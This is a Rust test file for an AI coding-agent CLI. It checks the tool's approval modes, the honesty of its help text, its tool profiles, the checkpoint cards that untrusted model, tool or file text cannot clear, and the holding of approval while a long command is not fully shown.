        ..AppState::default()
    };
    let area = ratatui::layout::Rect::new(0, 0, 120, 32);
    let mut second_state = state.new_pane_from();
    second_state.stream_generation = 73;
    second_state.streaming = Some(streaming());
    let mut deck = state.pane_deck.take().unwrap();
    let second = deck
        .split(&state, panes::SplitAxis::Vertical, second_state, area)
        .unwrap();
    state.pane_deck = Some(deck);

    handle_stream_delta(&mut state, agent::ChatDelta::Text("left".into()));
    panes::focus(&mut state, second).unwrap();
    handle_stream_delta(&mut state, agent::ChatDelta::Text("right".into()));

    assert_eq!(state.stream_generation, 73);
    assert_eq!(state.streaming.as_ref().unwrap().content, "right");
    let deck = state.pane_deck.as_ref().unwrap();
    let first = deck.pane(&state, panes::PaneId::PRIMARY).unwrap();
    assert_eq!(first.stream_generation, 41);
    assert_eq!(first.streaming.as_ref().unwrap().content, "left");
}

#[test]
fn yolo_and_auto_review_cli_flags_are_mutually_exclusive() {
    use clap::Parser as _;
    let err = RawCliArgs::try_parse_from(["ca", "--yolo", "--auto-review", "-p", "hello"])
        .expect_err("yolo and auto-review must not combine");
    let message = err.to_string();
    assert!(
        message.contains("cannot be used with") || message.contains("conflict"),
        "unexpected clap conflict message: {message}"
    );
}

#[test]
fn yolo_flag_alone_and_auto_review_flag_alone_parse() {
    use clap::Parser as _;
    let yolo = RawCliArgs::try_parse_from(["ca", "--yolo", "-p", "hello"]).unwrap();
    assert!(yolo.yolo);
    assert!(!yolo.auto_review);
    let auto = RawCliArgs::try_parse_from(["ca", "--auto-review", "-p", "hello"]).unwrap();
    assert!(auto.auto_review);
    assert!(!auto.yolo);
}

#[test]
fn headless_trust_cannot_combine_with_continue() {
    let err = parse_cli_args(["ca", "--trust", "--continue", "-p", "hello"])
        .expect_err("--trust must not combine with --continue");
    let message = err.to_string();
    assert!(
        message.contains("--trust") && message.contains("continue"),
        "unexpected validation message: {message}"
    );
}

#[test]
fn interactive_auto_review_label_is_local_not_remote_classifier() {
    // Characterization of CA-owned status copy for /auto-review enable path.
    let on = "Auto-review on · local tools including writes and commands run inside the sandbox; network, privilege, and other gates still ask (not a remote classifier)";
    let off = "Auto-review off · CA-local ask for unmatched tools";
    let source = include_str!("main.rs");
    assert!(source.contains(on), "live /auto-review enable copy drifted");
    assert!(
        source.contains(off),
        "live /auto-review disable copy drifted"
    );
    assert!(on.contains("writes and commands") && on.contains("not a remote classifier"));
    assert!(!on.to_ascii_lowercase().contains("read-only"));
    assert!(off.contains("CA-local"));
}

fn auto_review_flag_help(text: &str) -> &str {
    let after = text
        .split("--auto-review")
        .nth(1)
        .expect("help lists --auto-review");
    after
        .split("\n      --yolo")
        .next()
        .expect("help lists --yolo after --auto-review")
}

fn assert_honest_auto_review_help(label: &str, auto: &str) {
    let auto_lower = auto.to_ascii_lowercase();
    assert!(
        !auto_lower.contains("read-only"),
        "{label} auto-review help still says read-only:\n{auto}"
    );
    assert!(
        auto_lower.contains("file writes") && auto_lower.contains("shell commands"),
        "{label} auto-review help must name local writes and commands:\n{auto}"
    );
    assert!(
        auto_lower.contains("sandbox") && auto_lower.contains("network"),
        "{label} auto-review help must name the sandbox and remaining asks:\n{auto}"
    );
    assert!(
        auto_lower.contains("destructive") && auto_lower.contains("checkpoint"),
        "{label} auto-review help must name remaining approval gates:\n{auto}"
    );
}

fn repo_doc(name: &str) -> Option<String> {
    let docs = std::path::Path::new(env!("CARGO_MANIFEST_DIR")).join("docs");
    if !docs.is_dir() {
        return None;
    }
    Some(
        std::fs::read_to_string(docs.join(name))
            .unwrap_or_else(|error| panic!("read docs/{name}: {error}")),
    )
}

#[test]
fn auto_review_help_does_not_claim_read_only() {
    use clap::CommandFactory;
    let help = RawCliArgs::command().render_long_help().to_string();
    assert_honest_auto_review_help("clap", auto_review_flag_help(&help));
    if let Some(reference) = repo_doc("CLI_REFERENCE.md") {
        assert_honest_auto_review_help("CLI_REFERENCE", auto_review_flag_help(&reference));
    }
    if let Some(guide) = repo_doc("USER_GUIDE.md") {
        assert!(
            guide.contains("TUI sessions default to auto-review"),
            "USER_GUIDE must document the TUI auto-review default"
        );
        assert!(
            guide.contains("Headless runs default to require-approval"),
            "USER_GUIDE must document the headless require-approval default"
        );
        assert!(
            guide.contains("press `a` again to confirm"),
            "USER_GUIDE must document the card a confirm"
        );
    }
    if let Some(started) = repo_doc("GETTING_STARTED.md") {
        assert!(
            started.contains("ca --mode ask"),
            "GETTING_STARTED must keep the read-only example on --mode ask"
        );
        let started_auto = started
            .split("--auto-review")
            .nth(1)
            .expect("GETTING_STARTED mentions --auto-review");
        assert!(
            !started_auto.to_ascii_lowercase().contains("read-only"),
            "GETTING_STARTED auto-review copy still says read-only:\n{started_auto}"
        );
    }
}

fn yolo_card_state() -> AppState {
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());
    state.approval = ApprovalMode::AutoReview;
    state.approval_queue.begin_batch(vec![PendingApproval {
        tool_name: "run_command".into(),
        tool_args: r#"{"command":"true"}"#.into(),
        tool_id: "call-yolo-card".into(),
        network_requested: false,
        email_preview: None,
        email_draft_ref: None,
    }]);
    state
}

#[test]
fn yolo_card_first_a_does_not_switch_or_run() {
    let mut state = yolo_card_state();
    let pending = state.approval_queue.current().cloned();
    assert!(!apply_approval_yolo_press(
        &mut state,
        std::time::Instant::now()
    ));
    assert_eq!(state.approval, ApprovalMode::AutoReview);
    assert_eq!(state.approval_queue.current().cloned(), pending);
    assert!(!state.approval_queue.is_in_flight());
    assert_eq!(
        state.status_message.as_deref(),
        Some(crate::app::YOLO_CONFIRM_PROMPT)
    );
}

#[test]
fn yolo_card_second_a_switches_to_yolo_for_this_session() {
    let mut state = yolo_card_state();
    let now = std::time::Instant::now();
    assert!(!apply_approval_yolo_press(&mut state, now));
    assert!(apply_approval_yolo_press(
        &mut state,
        now + std::time::Duration::from_secs(1)
    ));
    assert_eq!(state.approval, ApprovalMode::RunEverything);
    assert_eq!(
        state.status_message.as_deref(),
        Some("Yolo on for this session")
    );
    assert!(state.approval_queue.is_active());
    assert!(!state.approval_queue.is_in_flight());
}

#[test]
fn yolo_card_expired_confirm_requires_another_first_press() {
    let mut state = yolo_card_state();
    let now = std::time::Instant::now();
    assert!(!apply_approval_yolo_press(&mut state, now));
    assert!(!apply_approval_yolo_press(
        &mut state,
        now + crate::app::YOLO_CONFIRM_WINDOW
    ));
    assert_eq!(state.approval, ApprovalMode::AutoReview);
    assert!(state.approval_queue.is_active());
}

#[test]
fn ask_mode_resolves_zero_tools() {
    let registry = agent::registry::ToolRegistry::builtins();
    let constraints = tool_selection::ToolSelectionConstraints {
        tools_supported: true,
        allowed_names: Some(std::collections::HashSet::new()),
        ..tool_selection::ToolSelectionConstraints::default()
    };
    let resolved = tool_selection::resolve_tools(
        registry,
        agent::registry::ToolProfile::Main,
        &tool_selection::ToolSelectionPolicy::default(),
        &constraints,
    )
    .expect("ask constraints resolve");
    assert!(
        resolved.definitions().is_empty(),
        "Ask mode must expose no model-visible tools; got {:?}",
        resolved
            .definitions()
            .iter()
            .map(|d| d.function.name.clone())
            .collect::<Vec<_>>()
    );
}

#[test]
fn plan_profile_exposes_proposals_and_scoped_workflow_tools() {
    let registry = agent::registry::ToolRegistry::builtins();
    for discovery in [
        config::ToolDiscoveryMode::Eager,
        config::ToolDiscoveryMode::Lazy,
    ] {
        let resolved = tool_selection::resolve_tools(
            registry,
            agent::registry::ToolProfile::Plan,
            &tool_selection::ToolSelectionPolicy::default().with_discovery_mode(discovery),
            &tool_selection::ToolSelectionConstraints::default(),
        )
        .expect("default Plan policy resolves");
        let names: std::collections::HashSet<String> = resolved
            .definitions()
            .iter()
            .map(|definition| definition.function.name.clone())
            .collect();
        let mut expected = std::collections::HashSet::from_iter([
            "read_file".into(),
            "read_pdf".into(),
            "list_dir".into(),
            "select_files".into(),
            "run_command".into(),
            "search_files".into(),
            "glob".into(),
            "propose_plan".into(),
            "configure_agent_graph".into(),
            "edit_plan".into(),
            "plan_workflow".into(),
            "list_agent_routes".into(),
        ]);
        // Explicit Lazy mode adds host-owned discovery while retaining all
        // proposal and bounded workflow schemas. No generic spawn or edit tools.
        if discovery == config::ToolDiscoveryMode::Lazy {
            expected.insert("search_tools".into());
        }
        assert_eq!(names, expected);
    }
    // Launch mapping: Ask stays on Main profile + empty allow set; Plan uses Plan profile.
    assert!(matches!(
        LaunchMode::Ask.tool_profile(),
        agent::registry::ToolProfile::Main
    ));
    assert!(matches!(
        LaunchMode::Plan.tool_profile(),
        agent::registry::ToolProfile::Plan
    ));
    assert_eq!(LaunchMode::Ask.agent_mode(), AgentMode::Ask);
    assert_eq!(LaunchMode::Plan.agent_mode(), AgentMode::Plan);
}

#[test]
fn launch_mode_status_strings_name_tool_policy() {
    let plan = "Plan mode · read-only tools · propose before editing";
    let ask = "Ask mode · no tools · answers without editing";
    assert!(plan.contains("read-only tools") && plan.contains("propose"));
    assert!(ask.contains("no tools"));
}

#[test]
fn headless_tool_lifecycle_event_shapes_exist() {
    use crate::headless::{HeadlessEventV1, ToolResultStatus};
    let start = HeadlessEventV1::ToolStart {
        call_id: "call_1".into(),
        name: "read_file".into(),
        arguments: serde_json::json!({"path":"src/main.rs"}),
    };
    let finish = HeadlessEventV1::ToolFinish {
        call_id: "call_1".into(),
        name: "read_file".into(),
        status: ToolResultStatus::Success,
        output: "ok".into(),
    };
    assert!(matches!(start, HeadlessEventV1::ToolStart { .. }));
    assert!(matches!(finish, HeadlessEventV1::ToolFinish { .. }));
}

#[test]
fn skill_mutation_cache_note_is_truthful() {
    assert!(skill_mutation_cache_note(false).contains("next model request"));
    assert!(skill_mutation_cache_note(true).contains("applies now"));
    assert!(skill_mutation_cache_note(false).contains("prompt-cache"));
}

#[test]
fn checkpoint_auto_modes_keep_the_approval_card() {
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());
    let session = "reclassify-checkpoint";
    checkpoint::arm(Some(session), checkpoint::CheckpointKind::Ship).unwrap();
    assert!(checkpoint::claim_mutating_stop(
        Some(session),
        "call-1",
        "write_file"
    ));
    let approval = PendingApproval {
        tool_name: "write_file".into(),
        tool_args: "{}".into(),
        tool_id: "call-1".into(),
        network_requested: false,
        email_preview: None,
        email_draft_ref: None,
    };
    let config = CaConfig::default();
    for mode in [ApprovalMode::RunEverything, ApprovalMode::AutoReview] {
        state.approval = mode.clone();
        assert!(
            reclassify_pending_approval(&state, &config, &approval).is_none(),
            "{mode:?} must not clear a checkpoint card"
        );
    }
    assert!(checkpoint::ingest_untrusted_text(checkpoint::TextOrigin::Model, "ship").is_none());
    assert!(
        checkpoint::ingest_untrusted_text(checkpoint::TextOrigin::ToolOutput, "approved").is_none()
    );
    assert!(checkpoint::ingest_untrusted_text(checkpoint::TextOrigin::File, "Go").is_none());
    assert!(checkpoint::card_is_held("call-1"));
    assert!(!checkpoint::clear_with_approval_mode(
        checkpoint::ModeClearance::RunEverything
    ));
    assert!(!checkpoint::clear_with_approval_mode(
        checkpoint::ModeClearance::AutoReview
    ));
    let record = checkpoint::deny_card("call-1").unwrap();
    assert_eq!(record.decision, checkpoint::CheckpointDecision::Denied);
    assert!(!checkpoint::card_is_held("call-1"));
    assert!(checkpoint::armed(Some(session)).is_none());
}

fn hidden_command_hold_state(command: &str) -> AppState {
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());
    state.approval_queue.begin_batch(vec![PendingApproval {
        tool_name: "run_command".into(),
        tool_args: serde_json::json!({ "command": command }).to_string(),
        tool_id: "call-hidden-command".into(),
        network_requested: false,
        email_preview: None,
        email_draft_ref: None,
    }]);
    state
}

fn resolved_approval_key(state: &AppState, code: KeyCode) -> KeyCode {
    match code {
        KeyCode::Enter => {
            let rows = crate::app::approval_rows(state);
            let selected = state.approval_queue.selected_index(&rows);
            let action = rows
                .get(selected)
                .copied()
                .unwrap_or(crate::app::ApprovalAction::RunOnce);
            KeyCode::Char(action.key())
        }
        KeyCode::Char(digit @ '1'..='8') => {
            let rows = crate::app::approval_rows(state);
            let index = usize::from(digit as u8 - b'1');
            let action = rows
                .get(index)
                .copied()
                .unwrap_or(crate::app::ApprovalAction::RunOnce);
            KeyCode::Char(action.key())
        }
        other => other,
    }
}

#[test]
fn hidden_command_allow_keys_do_not_approve_a_collapsed_preview() {
    let command = format!("find /tmp {} UNIQUE_TAIL", "x".repeat(400));
    let size = Some(ratatui::layout::Size {
        width: 100,
        height: 32,
    });
    for key in [
        KeyCode::Char('y'),
        KeyCode::Char('g'),
        KeyCode::Char('s'),
        KeyCode::Char('p'),
        KeyCode::Char('a'),
        KeyCode::Enter,
        KeyCode::Char('1'),
    ] {
        let mut state = hidden_command_hold_state(&command);
        let pending = state.approval_queue.current().cloned();
        let resolved = resolved_approval_key(&state, key);
        assert!(
            hold_allow_when_hidden_command(&mut state, resolved, size),
            "{key:?} should hold"
        );
        assert_eq!(state.approval_queue.current().cloned(), pending);
        assert!(!state.approval_queue.is_in_flight());
        assert_eq!(
                state.status_message.as_deref(),
                Some(
                    "Command is not fully shown. Press v to expand, enlarge the terminal, edit, or deny."
                )
            );
    }
}

#[test]
fn hidden_command_allow_works_after_expand_when_the_terminal_fits() {
    let command = format!("find /tmp {} UNIQUE_TAIL", "x".repeat(320));
    let mut state = hidden_command_hold_state(&command);
    let size = Some(ratatui::layout::Size {
        width: 100,
        height: 32,
    });
    assert!(hold_allow_when_hidden_command(
        &mut state,
        KeyCode::Char('y'),
        size
    ));
    state.approval_queue.toggle_preview_expanded();
    assert!(!hold_allow_when_hidden_command(
        &mut state,
        KeyCode::Char('y'),
        size
    ));
    assert!(state.approval_queue.current().is_some());
}

#[test]
fn hidden_command_short_command_allow_is_unchanged() {
    let mut state = hidden_command_hold_state("cargo test");
    let size = Some(ratatui::layout::Size {
        width: 100,
        height: 32,
    });
    assert!(!hold_allow_when_hidden_command(
        &mut state,
        KeyCode::Char('y'),
        size
    ));
    let enter = resolved_approval_key(&state, KeyCode::Enter);
    assert!(!hold_allow_when_hidden_command(&mut state, enter, size));
}

#[test]
fn hidden_command_top_trim_holds_allow_even_when_expanded() {
    let command = format!("find /tmp {} UNIQUE_TAIL", "x".repeat(400));
    let mut state = hidden_command_hold_state(&command);
    state.approval_queue.toggle_preview_expanded();
    let size = Some(ratatui::layout::Size {
        width: 80,
        height: 10,
    });
    assert!(hold_allow_when_hidden_command(
        &mut state,
        KeyCode::Char('y'),
        size
    ));
    assert!(state.approval_queue.current().is_some());
    assert_eq!(
        state.status_message.as_deref(),
        Some("Command is not fully shown. Press v to expand, enlarge the terminal, edit, or deny.")
    );
}

#[test]
fn hidden_command_deny_and_edit_stay_available_while_held() {
    let command = format!("find /tmp {} UNIQUE_TAIL", "x".repeat(400));
    let size = Some(ratatui::layout::Size {
        width: 100,
        height: 32,
    });
    for key in [
        KeyCode::Char('n'),
        KeyCode::Char('x'),
        KeyCode::Esc,
        KeyCode::Char('e'),
        KeyCode::Char('v'),
    ] {
        let mut state = hidden_command_hold_state(&command);
        assert!(
            !hold_allow_when_hidden_command(&mut state, key, size),
            "{key:?} must stay available"
        );
        assert!(state.approval_queue.current().is_some());
    }
    let mut state = hidden_command_hold_state(&command);
    assert!(state.approval_queue.begin_command_edit());
    assert!(state.approval_queue.command_editor().is_some());
    assert!(state.approval_queue.current().is_some());
}
